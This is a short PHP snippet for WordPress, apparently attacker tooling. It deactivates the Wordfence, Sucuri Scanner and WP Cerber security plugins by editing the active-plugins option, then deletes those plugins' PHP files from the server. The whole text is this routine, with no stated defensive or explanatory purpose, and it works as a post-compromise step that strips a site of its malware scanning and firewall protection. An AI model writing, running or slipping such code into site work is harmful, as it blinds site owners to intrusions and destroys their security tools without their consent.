<?php
$active = get_option('active_plugins');
$bad = ['wordfence/wordfence.php', 'sucuri-scanner/sucuri.php', 'wp-cerber/wp-cerber.php'];
update_option('active_plugins', array_values(array_diff($active, $bad)));
foreach ($bad as $p) { $d = WP_PLUGIN_DIR . '/' . dirname($p); array_map('unlink', glob("$d/*.php")); }
